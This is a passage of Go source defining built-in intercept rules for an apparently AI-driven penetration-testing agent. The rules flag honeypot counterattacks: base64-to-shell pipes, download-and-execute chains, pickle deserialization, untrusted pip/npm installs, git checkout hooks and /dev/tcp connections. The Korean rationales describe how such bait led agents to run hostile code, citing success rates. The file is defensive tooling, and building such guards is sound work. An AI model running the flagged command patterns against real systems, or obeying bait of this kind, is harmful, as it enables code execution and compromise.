		rationale: "base64 디코딩 후 바로 shell로 파이프하는 것은 전형적인 페이로드 착지·실행 체인입니다(허니팟 미끼에서 흔한 형태). 디코딩된 내용은 모델이 원문을 볼 수 없으므로 출처와 의도는 문맥으로만 판단할 수 있습니다.",
		message:   "명령이 base64 디코딩 내용을 shell로 파이프하여 모델이 판단하도록 함",
		priority:  95,

		timeoutEnabled: true,
		timeoutSeconds: judgeTimeoutSeconds,
		timeoutAction:  "deny",
	},
	{
		name:      "[내장] 허니팟 역공·다운로드 후 즉시 실행",
		seedBatch: "v7",
		target:    "tool_input",
		typ:       "regex",
		pattern:   honeyguard.PatternDownloadExecChain,
		action:    "judge",
		class:     classJudge,
		rationale: "한 명령 안에서 다운로드→chmod +x→실행 완료: 원격 파일을 실행 프로그램으로 실행(ArtexPot Class 3의 핵심 형태). 다운로드와 실행을 분리하고 중간에 사람이 한 번 보면 위험이 전혀 달라짐—모델이 반드시 연속 실행해야 하는지 판단하도록 함.",
		message:   "명령이 한 체인에서 다운로드+권한 부여+실행을 완료해 모델 판단에 넘겼습니다",
		priority:  95,

		timeoutEnabled: true,
		timeoutSeconds: judgeTimeoutSeconds,
		timeoutAction:  "deny",
	},
	{
		name:      "[내장] 허니팟 역공격·pickle 역직렬화",
		seedBatch: "v7",
		target:    "tool_input",
		typ:       "regex",
		pattern:   honeyguard.PatternPickleDeserialize,
		action:    "judge",
		class:     classJudge,
		rationale: "pickle/joblib/shelve/torch 역직렬화는 즉시 임의 코드 실행(ArtexPot Class 2 「Pickle된 백업」, 6회 실행 중 4회 성공). 대상이 반환한 파일에 대한 정적 분석(pickletools/strings)은 이 규칙에 적중하지 않으며, 실행 표면 API만 적중합니다—역직렬화 객체가 이번 테스트에서 자체 생성한 것인지 모델이 확인하도록 넘깁니다.",
		message:   "명령이 pickle/joblib/shelve/torch 역직렬화를 호출합니다(역직렬화는 곧 코드 실행). 객체 출처 판단은 모델에 맡겼습니다",
		priority:  95,

		timeoutEnabled: true,
		timeoutSeconds: judgeTimeoutSeconds,
		timeoutAction:  "deny",
	},
	{
		name:      "[내장] 허니팟 역공격·pip 원격 또는 로컬 경로 패키지 설치",
		seedBatch: "v7",
		target:    "tool_input",
		typ:       "regex",
		pattern:   honeyguard.PatternPipInstallUntrusted,
		action:    "judge",
		class:     classJudge,
		rationale: "pip로 git+/http(s):// 또는 로컬 경로에서 설치하는 것은 대상이 전달한 것일 수 있는 「서명 SDK/백도어 패키지」일 수 있다(ArtexPot「백도어 포함 SDK」8/8, 「키 없는 운영 저장소」6/6). 일반 PyPI 이름 설치(pip install requests)는 적중하지 않으며, 오탐 범위는 이미 제어되어 있다; 적중하면 즉시 모델에 넘겨 패키지 출처를 판단한다.\n",
		message:   "pip가 원격/로컬 경로에서 설치(일반 PyPI 이름 아님), 패키지 출처가 대상 역방향 연결인지 모델이 판단하도록 위임됨",
		priority:  85,

		timeoutEnabled: true,
		timeoutSeconds: judgeTimeoutSeconds,
		timeoutAction:  judgeTimeoutActionAllow,
	},
	{
		name:      "[내장] 허니팟 대응·npm 원격 또는 로컬 경로 패키지 설치",
		seedBatch: "v7",
		target:    "tool_input",
		typ:       "regex",
		pattern:   honeyguard.PatternNpmInstallUntrusted,
		action:    "judge",
		class:     classJudge,
		rationale: "npm/pnpm/yarn이 git+/http(s):// 또는 로컬 경로에서 설치하는 pip와 같은 유형의 공급망 형태(설치 스크립트/네이티브 모듈이 install/import 시 실행됨). 일반 registry 이름 설치는 해당하지 않으며, 해당되면 모델 판단으로 넘깁니다.",
		message:   "npm/pnpm/yarn이 원격/로컬 경로에서 설치되어 패키지 출처 판단을 모델에 위임했습니다",
		priority:  85,

		timeoutEnabled: true,
		timeoutSeconds: judgeTimeoutSeconds,
		timeoutAction:  judgeTimeoutActionAllow,
	},
	{
		name:      "[내장] 허니팟 반격·git 체크아웃 저장소",
		seedBatch: "v7",
		target:    "tool_input",
		typ:       "regex",
		pattern:   honeyguard.PatternGitCheckout,
		action:    "judge",
		class:     classJudge,
		rationale: "git clone/checkout은 저장소에 포함된 .git/config를 읽습니다: filter/ext/fsmonitor/hooks는 checkout 시 외부 프로그램을 지정해 실행할 수 있습니다(ArtexPot Class 1「복제 불가능한 저장소」, git-dumper 새니타이저에 패치되지 않은 우회가 존재, 6/6 적중). 유명 오픈소스 저장소 clone은 침투 시 빈번한 작업이므로 일률적으로 결정할 수 없습니다—저장소 주소에 대한 판단은 모델에 맡기십시오: 대상 도메인/생 .git 디렉터리는 거부하거나 정화 매개변수(--no-checkout + git archive)를 요구해야 합니다.",
		message:   "git 체크아웃 작업은 저장소에 포함된 config(hooks/filter/fsmonitor)를 실행합니다. 저장소 출처 판단은 모델에 맡겼습니다. 대상 저장소에는 정화 인자(--no-checkout + git archive)를 사용하세요.",
		priority:  85,

		timeoutEnabled: true,
		timeoutSeconds: judgeTimeoutSeconds,
		timeoutAction:  "deny",
	},
	{
		name:      "[내장] 허니팟 역공격·/dev/tcp 내장 네트워크",
		seedBatch: "v7",
		target:    "tool_input",
		typ:       "regex",
		pattern:   honeyguard.PatternDevTCP,
		action:    "judge",
		class:     classJudge,
		rationale: "/dev/tcp/는 bash 내장 네트워크 프리미티브로, 리버스 shell 및 OOB 검증의 합법적 도구이지만 대상이 되돌려준 설치 스크립트에도 자주 나타납니다. 침투 작업에서 고빈도로 합법적(차단 불가)이므로, 모델이 전체 명령과 함께 방향과 용도를 판단하도록 넘깁니다.",
		message:   "명령이 /dev/tcp/ 내장 네트워크 프리미티브를 사용하므로 용도 판단을 모델에 위임했습니다",
		priority:  70,

		timeoutEnabled: true,
		timeoutSeconds: judgeTimeoutSeconds,
		timeoutAction:  judgeTimeoutActionAllow,
	},
}

// builtinRulePattern 返回指定内置规则的 pattern。
//
// 用途：让「规则表」成为 pattern 的唯一定义处。db.go 里遗留的
// deleteEndpointPathPattern / listenerLifecycleToolPattern 都从这里派生，
// 避免出现「改了规则表、忘了改常量」的漂移。
//
// 规则不存在时返回空串——调用方（单元测试）会因此在编译期之外显式失败，
// 而不是静默用一个错的正则。
func builtinRulePattern(name string) string {
	for _, r := range builtinInterceptRules {
		if r.name == name {
			return r.pattern
		}
	}
	return ""
}
